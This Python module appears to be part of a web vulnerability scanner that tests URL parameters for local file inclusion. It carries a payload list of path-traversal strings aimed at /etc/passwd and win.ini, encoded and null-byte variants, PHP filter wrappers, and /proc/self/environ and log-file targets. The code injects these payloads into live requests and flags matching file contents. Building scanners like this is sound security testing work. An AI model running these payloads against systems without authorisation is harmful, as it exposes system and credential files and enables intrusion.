"""
Module: lfi - Local File Inclusion detection
"""

from urllib.parse import urlparse, parse_qs, urlencode, urlunparse

LFI_PARAMS = [
    "file", "page", "include", "path", "template", "view",
    "doc", "document", "folder", "dir", "directory",
    "pg", "style", "php_path", "content", "module",
    "load", "read", "show", "layout", "theme",
]

PAYLOADS = [
    # Unix - direct
    "../../../../etc/passwd",
    "../../../../../../etc/passwd",
    "/etc/passwd",
    # URL encoded
    "..%2F..%2F..%2F..%2Fetc%2Fpasswd",
    "%2F%2F%2F%2Fetc%2Fpasswd",
    # Double encoded
    "..%252F..%252Fetc%252Fpasswd",
    # Null byte (older PHP)
    "../../../../etc/passwd%00",
    "../../../../etc/passwd%00.jpg",
    # Windows
    "..\\..\\..\\windows\\win.ini",
    "..%5C..%5C..%5Cwindows%5Cwin.ini",
    # PHP wrappers
    "php://filter/convert.base64-encode/resource=/etc/passwd",
    "php://filter/read=string.rot13/resource=/etc/passwd",
    "php://input",
    # Log poisoning targets (just inclusion, not poisoning)
    "/var/log/apache2/access.log",
    "/var/log/nginx/access.log",
    "/proc/self/environ",
    "/proc/self/cmdline",
]

LFI_SIGNATURES = [
    "root:x:0:0",
    "daemon:x:",
    "www-data",
    "[extensions]",           # win.ini
    "for 16-bit app support",
    "HTTP_USER_AGENT",        # environ
    "/bin/bash",
    "/usr/sbin/nologin",
]


def _inject_param(url, param, payload):
    parsed = urlparse(url)
    params = parse_qs(parsed.query, keep_blank_values=True)
    params[param] = [payload]
    new_query = urlencode(params, doseq=True)
    return urlunparse(parsed._replace(query=new_query))


def run(urls, config, requester, logger):
    findings = []
    tested = set()

    for url in urls:
        parsed = urlparse(url)
        params = parse_qs(parsed.query)

        # Only test likely LFI parameters
        lfi_params = [p for p in params if any(kw in p.lower() for kw in LFI_PARAMS)]

        # Also test ALL params if they have path-like values
        for p, vals in params.items():
            for v in vals:
                if "/" in v or "\\" in v or "." in v:
                    if p not in lfi_params:
                        lfi_params.append(p)

        for param in lfi_params:
            for payload in PAYLOADS:
                key = f"{url}:{param}:{payload[:20]}"
                if key in tested:
                    continue
                tested.add(key)

                test_url = _inject_param(url, param, payload)
                resp = requester.get(test_url)
                if not resp:
                    continue

                body = resp["text"]
                for sig in LFI_SIGNATURES:
                    if sig.lower() in body.lower():
                        findings.append({
                            "module": "lfi",
                            "severity": "Critical",
                            "url": test_url,
                            "title": f"Local File Inclusion: param={param}",
                            "description": f"LFI signature '{sig}' found in response. File contents may be disclosed.",
                            "evidence": f"Payload: {payload} | Signature: '{sig}'",
                        })
                        break  # One finding per param/payload pair

                # PHP wrapper: base64 response check
                if "base64-encode" in payload and resp["status"] == 200:
                    import base64
                    try:
                        decoded = base64.b64decode(body.strip()).decode()
                        if "root:" in decoded or "<?php" in decoded:
                            findings.append({
                                "module": "lfi",
                                "severity": "Critical",
                                "url": test_url,
                                "title": f"LFI via PHP Filter (Base64): param={param}",
                                "description": "PHP filter wrapper returned base64-encoded file contents.",
                                "evidence": f"Decoded snippet: {decoded[:100]}",
                            })
                    except Exception:
                        pass

    return findings
